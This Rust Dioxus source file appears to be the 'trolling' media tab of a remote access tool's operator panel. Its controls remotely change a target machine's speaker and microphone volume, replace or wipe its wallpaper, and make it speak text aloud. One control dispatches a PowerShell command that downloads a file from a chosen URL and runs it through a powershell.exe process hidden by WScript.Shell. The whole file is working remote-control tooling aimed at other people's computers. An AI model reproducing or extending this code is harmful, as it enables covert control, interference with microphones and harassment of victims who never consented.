use dioxus::prelude::*;
use lucide_dioxus::{Volume2, VolumeX, Play, Monitor, Info, Mic, MicOff};
use shared::models::shell::ShellType;
use shared::models::trolling::*;
use crate::auth_state::AuthState;

#[component]
pub fn MediaTab(
    hwid: String,
    volume_pct: Signal<Option<i32>>,
    is_muted: Signal<Option<bool>>,
    mic_volume_pct: Signal<Option<i32>>,
    mic_is_muted: Signal<Option<bool>>,
    audio_url: Signal<String>,
    audio_repeat: Signal<bool>,
    audio_playing: Signal<bool>,
    audio_status: Signal<String>,
    background_url: Signal<String>,
    background_status: Signal<String>,
    on_dispatch_cmd: EventHandler<(ShellType, String)>,
    last_vol_interaction: Signal<u64>,
    last_mic_interaction: Signal<u64>,
) -> Element {
    let auth = use_context::<AuthState>();
    let mut tts_text = use_signal(|| "Hello from Operator".to_string());

    let dispatch_trolling = {
        let hwid = hwid.clone();
        let auth = auth.clone();
        move |endpoint: &'static str, payload: serde_json::Value| {
            let hwid = hwid.clone();
            let auth = auth.clone();
            spawn(async move {
                let api_url = AuthState::api_url();
                if let Some(c) = auth.api_client() {
                    let _ = c.post(format!("{}/api/clients/{}/trolling/{}", api_url, hwid, endpoint))
                        .json(&payload)
                        .send()
                        .await;
                }
            });
        }
    };

    rsx! {
        h3 { style: "margin: 0 0 1rem 0; font-size: 1.1rem; font-weight: 600; color: #f8fafc; border-bottom: 1px solid rgba(255, 255, 255, 0.05); padding-bottom: 0.4rem;",
            "Audio & Media Configuration"
        }

        div { style: "display: flex; flex-direction: column; gap: 0.75rem;",

            // Row 1: System Volume
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px; flex: 1;",
                    span { style: "color: #d97706; display: flex;",
                        Volume2 { size: 16 }
                    }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9; min-width: 90px;",
                        "Host Volume"
                    }
                    span {
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Remotely adjust or completely mute the target client audio system natively.",
                        Info { size: 14 }
                    }
                    span { style: "font-size: 0.75rem; color: #64748b; margin-left: 8px; min-width: 35px;",
                        if let Some(vol) = volume_pct() {
                            "{vol}%"
                        } else {
                            "Syncing..."
                        }
                    }
                    input {
                        r#type: "range",
                        min: "0",
                        max: "100",
                        value: "{volume_pct().unwrap_or(0)}",
                        disabled: "{volume_pct().is_none()}",
                        style: format!("width: 140px; height: 4px; {}", if volume_pct().is_none() { "cursor: not-allowed; opacity: 0.5;" } else { "cursor: pointer;" }),
                        oninput: move |e| {
                            if let Ok(val) = e.value().parse::<i32>() {
                                volume_pct.set(Some(val));
                                is_muted.set(Some(false));
                                last_vol_interaction.set(chrono::Utc::now().timestamp_millis() as u64);
                            }
                        },
                        onchange: {
                            let dt = dispatch_trolling.clone();
                            move |e| {
                                if let Ok(val) = e.value().parse::<i32>() {
                                    let req = VolumeRequest { level: val, mute: is_muted().unwrap_or(false) };
                                    dt("volume", serde_json::to_value(req).unwrap());
                                }
                            }
                        },
                    }
                }
                button {
                    disabled: "{is_muted().is_none()}",
                    style: format!(
                        "padding: 0.35rem 0.8rem; border-radius: 6px; border: none; font-size: 0.78rem; font-weight: 600; display: flex; align-items: center; gap: 4px; transition: background 0.15s; {}",
                        if is_muted().is_none() {
                            "background: rgba(255,255,255,0.02); color: #475569; cursor: not-allowed; border: 1px solid rgba(255,255,255,0.02);".to_string()
                        } else if is_muted().unwrap_or(false) {
                            "background: #dc2626; color: white; cursor: pointer;".to_string()
                        } else {
                            "background: rgba(255,255,255,0.04); color: #94a3b8; border: 1px solid rgba(255,255,255,0.05); cursor: pointer;".to_string()
                        },
                    ),
                    onclick: {
                        let dt = dispatch_trolling.clone();
                        move |_| {
                            if let Some(muted) = is_muted() {
                                let next_val = !muted;
                                is_muted.set(Some(next_val));
                                let req = VolumeRequest { level: volume_pct().unwrap_or(0), mute: next_val };
                                dt("volume", serde_json::to_value(req).unwrap());
                            }
                        }
                    },
                    VolumeX { size: 12 }
                    if is_muted().unwrap_or(false) {
                        "MUTED"
                    } else {
                        "MUTE"
                    }
                }
            }

            // Row 1b: Microphone Volume & Mute
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px; flex: 1;",
                    span { style: "color: #d97706; display: flex;",
                        Mic { size: 16 }
                    }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9; min-width: 90px;",
                        "Host Mic"
                    }
                    span {
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Remotely adjust or completely mute/silence the target client microphone input natively.",
                        Info { size: 14 }
                    }
                    span { style: "font-size: 0.75rem; color: #64748b; margin-left: 8px; min-width: 35px;",
                        if let Some(vol) = mic_volume_pct() {
                            "{vol}%"
                        } else {
                            "Syncing..."
                        }
                    }
                    input {
                        r#type: "range",
                        min: "0",
                        max: "100",
                        value: "{mic_volume_pct().unwrap_or(0)}",
                        disabled: "{mic_volume_pct().is_none()}",
                        style: format!("width: 140px; height: 4px; {}", if mic_volume_pct().is_none() { "cursor: not-allowed; opacity: 0.5;" } else { "cursor: pointer;" }),
                        oninput: move |e| {
                            if let Ok(val) = e.value().parse::<i32>() {
                                mic_volume_pct.set(Some(val));
                                mic_is_muted.set(Some(false));
                                last_mic_interaction.set(chrono::Utc::now().timestamp_millis() as u64);
                            }
                        },
                        onchange: {
                            let dt = dispatch_trolling.clone();
                            move |e| {
                                if let Ok(val) = e.value().parse::<i32>() {
                                    let req = MicRequest { level: val, mute: mic_is_muted().unwrap_or(false) };
                                    dt("mic", serde_json::to_value(req).unwrap());
                                }
                            }
                        },
                    }
                }
                button {
                    disabled: "{mic_is_muted().is_none()}",
                    style: format!(
                        "padding: 0.35rem 0.8rem; border-radius: 6px; border: none; font-size: 0.78rem; font-weight: 600; display: flex; align-items: center; gap: 4px; transition: background 0.15s; {}",
                        if mic_is_muted().is_none() {
                            "background: rgba(255,255,255,0.02); color: #475569; cursor: not-allowed; border: 1px solid rgba(255,255,255,0.02);".to_string()
                        } else if mic_is_muted().unwrap_or(false) {
                            "background: #dc2626; color: white; cursor: pointer;".to_string()
                        } else {
                            "background: rgba(255,255,255,0.04); color: #94a3b8; border: 1px solid rgba(255,255,255,0.05); cursor: pointer;".to_string()
                        },
                    ),
                    onclick: {
                        let dt = dispatch_trolling.clone();
                        move |_| {
                            if let Some(muted) = mic_is_muted() {
                                let next_val = !muted;
                                mic_is_muted.set(Some(next_val));
                                let req = MicRequest { level: mic_volume_pct().unwrap_or(0), mute: next_val };
                                dt("mic", serde_json::to_value(req).unwrap());
                            }
                        }
                    },
                    if mic_is_muted().unwrap_or(false) {
                        MicOff { size: 12 }
                    } else {
                        Mic { size: 12 }
                    }
                    if mic_is_muted().unwrap_or(false) { "MUTED" } else { "MUTE" }
                }
            }

            // Row 2: Sound Playback
            div { style: "display: flex; flex-direction: column; gap: 8px; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; justify-content: space-between;",
                    div { style: "display: flex; align-items: center; gap: 10px;",
                        span { style: "color: #d97706; display: flex;",
                            Volume2 { size: 16 }
                        }
                        span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;",
                            "Sound Playback Trigger"
                        }
                        span {
                            style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                            title: "Stream and play a public audio file (WAV/MP3) on target host speakers.",
                            Info { size: 14 }
                        }
                    }
                    div { style: "display: flex; align-items: center; gap: 12px;",
                        div { style: "display: flex; align-items: center; gap: 8px;",
                            label { class: "switch-container",
                                input {
                                    r#type: "checkbox",
                                    id: "audio_loop_opt",
                                    class: "switch-input",
                                    checked: audio_repeat(),
                                    onchange: move |_| audio_repeat.set(!audio_repeat()),
                                }
                                span { class: "switch-track",
                                    span { class: "switch-thumb" }
                                }
                            }
                            label {
                                r#for: "audio_loop_opt",
                                style: "font-size: 0.78rem; color: #94a3b8; cursor: pointer; user-select: none;",
                                "Repeat"
                            }
                        }
                        if audio_status() != "Stopped" {
                            span { style: "font-size: 0.76rem; color: #d97706; font-weight: 600; margin-right: 4px; padding: 0.2rem 0.5rem; background: rgba(217, 119, 6, 0.08); border-radius: 4px; border: 1px solid rgba(217, 119, 6, 0.15); animation: pulse 2s infinite;",
                                "{audio_status}"
                            }
                        }
                        button {
                            style: format!(
                                "display: inline-flex; align-items: center; gap: 4px; padding: 0.35rem 1rem; border-radius: 6px; border: none; font-size: 0.78rem; font-weight: 600; cursor: pointer; transition: all 0.15s; {}",
                                if audio_playing() {
                                    "background: #dc2626; color: white;"
                                } else {
                                    "background: #d97706; color: white;"
                                },
                            ),
                            onclick: move |_| {
                                let next_val = !audio_playing();
                                audio_playing.set(next_val);
                                if next_val {
                                    audio_status.set("Downloading...".to_string());
                                    let url = audio_url();
                                    let repeat = if audio_repeat() { "true" } else { "false" };
                                    
                                    // Use System.Media.SoundPlayer for reliable headless execution without window flashing.
                                    // Download file locally to a temp path so we can cleanly report "Downloading" and "Playing" states,
                                    // then launch the process completely hidden via WScript.Shell (Window Style 0).
                                    let cmd = format!(
                                        r#"Write-Output 'CUMSTER_AUDIO_STATUS:Downloading'; $url = '{}'; $temp = Join-Path $env:TEMP 'cumster_sound.wav'; try {{ [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -Uri $url -OutFile $temp -ErrorAction Stop; Write-Output 'CUMSTER_AUDIO_STATUS:Playing'; $innerCmd = '[void](\"CumsterSound\"); $p = New-Object System.Media.SoundPlayer; $p.SoundLocation = \"' + $temp + '\"'; if ('{}' -eq 'true') {{ $innerCmd += '; $p.PlayLooping(); while ($true) {{ Start-Sleep -Seconds 1 }}' }} else {{ $innerCmd += '; $p.PlaySync()' }}; $arguments = '-STA -NoProfile -NonInteractive -WindowStyle Hidden -Command \"' + $innerCmd + '\"'; $w = New-Object -ComObject WScript.Shell; $w.Run('powershell.exe ' + $arguments, 0, $false); }} catch {{ Write-Output 'CUMSTER_AUDIO_STATUS:Error'; }}"#,
                                        url,
                                        repeat
                                    );
                                    on_dispatch_cmd.call((ShellType::Powershell, cmd));
                                } else {
                                    audio_status.set("Stopped".to_string());
                                    let cmd = "(Get-CimInstance Win32_Process -Filter \"Name = 'powershell.exe'\" -ErrorAction SilentlyContinue) | Where-Object { $_.CommandLine -like '*CumsterSound*' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }";
                                    on_dispatch_cmd.call((ShellType::Powershell, cmd.to_string()));
                                }
                            },
                            Play { size: 12 }
                            if audio_playing() {
                                "Stop Play"
                            } else {
                                "Play Sound"
                            }
                        }
                    }
                }
                div { style: "display: flex; gap: 8px;",
                    input {
                        r#type: "text",
                        class: "premium-input",
                        placeholder: "Input public audio WAV/MP3 URL...",
                        style: "flex: 1; padding: 0.4rem 0.6rem; font-size: 0.78rem; border-radius: 6px; box-sizing: border-box;",
                        value: "{audio_url}",
                        oninput: move |e| audio_url.set(e.value()),
                    }
                }
            }

            // Row 3: Wallpaper changer
            div { style: "display: flex; flex-direction: column; gap: 8px; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; justify-content: space-between;",
                    div { style: "display: flex; align-items: center; gap: 10px;",
                        span { style: "color: #d97706; display: flex;",
                            Monitor { size: 16 }
                        }
                        span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;",
                            "Desktop Wallpaper Changer"
                        }
                        span {
                            style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                            title: "Remotely get, set or wipe the target desktop wallpaper background natively.",
                            Info { size: 14 }
                        }
                        span { style: "font-size: 0.75rem; color: #64748b; margin-left: 8px; font-family: monospace; max-width: 180px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap;",
                            "({background_status})"
                        }
                    }
                    div { style: "display: flex; gap: 6px;",
                        button {
                            style: "padding: 0.35rem 0.75rem; border: 1px solid rgba(255,255,255,0.05); border-radius: 6px; background: rgba(255,255,255,0.02); color: #94a3b8; font-size: 0.78rem; cursor: pointer; transition: background 0.15s; hover:background: rgba(255,255,255,0.05);",
                            onclick: move |_| {
                                background_status.set("Getting Current Wallpaper...".to_string());
                                let cmd = "Get-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop\\' -Name Wallpaper | Select-Object -ExpandProperty Wallpaper";
                                on_dispatch_cmd.call((ShellType::Powershell, cmd.to_string()));
                            },
                            "Get Current"
                        }
                        button {
                            style: "padding: 0.35rem 0.75rem; border: none; border-radius: 6px; background: #d97706; color: white; font-size: 0.78rem; font-weight: 600; cursor: pointer; transition: background 0.15s; hover:background: #b45309;",
                            onclick: {
                                let dt = dispatch_trolling.clone();
                                move |_| {
                                    background_status.set("Downloading & setting wallpaper natively...".to_string());
                                    let req = WallpaperRequest { url: background_url(), action: "set".to_string() };
                                    dt("wallpaper", serde_json::to_value(req).unwrap());
                                }
                            },
                            "Set Wallpaper"
                        }
                        button {
                            style: "padding: 0.35rem 0.75rem; border: 1px solid rgba(239, 68, 68, 0.2); border-radius: 6px; background: rgba(239, 68, 68, 0.08); color: #ef4444; font-size: 0.78rem; cursor: pointer; transition: background 0.15s; hover:background: rgba(239, 68, 68, 0.15);",
                            onclick: {
                                let dt = dispatch_trolling.clone();
                                move |_| {
                                    background_status.set("Removing wallpaper natively...".to_string());
                                    let req = WallpaperRequest { url: "".to_string(), action: "remove".to_string() };
                                    dt("wallpaper", serde_json::to_value(req).unwrap());
                                }
                            },
                            "Remove"
                        }
                    }
                }
                div { style: "display: flex; gap: 8px;",
                    input {
                        r#type: "text",
                        class: "premium-input",
                        placeholder: "Input public image URL (JPG/PNG)...",
                        style: "flex: 1; padding: 0.4rem 0.6rem; font-size: 0.78rem; border-radius: 6px; box-sizing: border-box;",
                        value: "{background_url}",
                        oninput: move |e| background_url.set(e.value()),
                    }
                }
            }

            // Row 4: Text-To-Speech (TTS) Voice Trigger
            div { style: "display: flex; flex-direction: column; gap: 8px; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; justify-content: space-between;",
                    div { style: "display: flex; align-items: center; gap: 10px;",
                        span { style: "color: #d97706; display: flex;",
                            Volume2 { size: 16 }
                        }
                        span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;",
                            "Text-To-Speech Voice"
                        }
                        span {
                            style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                            title: "Remotely make the target system read a custom message aloud using native Windows SAPI.",
                            Info { size: 14 }
                        }
                    }
                    button {
                        style: "padding: 0.35rem 1rem; border-radius: 6px; border: none; background: #d97706; color: white; font-size: 0.78rem; font-weight: 600; cursor: pointer; transition: background 0.15s; hover:background: #b45309;",
                        onclick: {
                            let dt = dispatch_trolling.clone();
                            move |_| {
                                let req = TtsRequest { text: tts_text() };
                                dt("tts", serde_json::to_value(req).unwrap());
                            }
                        },
                        "Speak"
                    }
                }
                div { style: "display: flex; gap: 8px;",
                    input {
                        r#type: "text",
                        class: "premium-input",
                        placeholder: "Type a message for target to speak aloud...",
                        style: "flex: 1; padding: 0.4rem 0.6rem; font-size: 0.78rem; border-radius: 6px; box-sizing: border-box;",
                        value: "{tts_text}",
                        oninput: move |e| tts_text.set(e.value()),
                    }
                }
            }
        }
    }
}
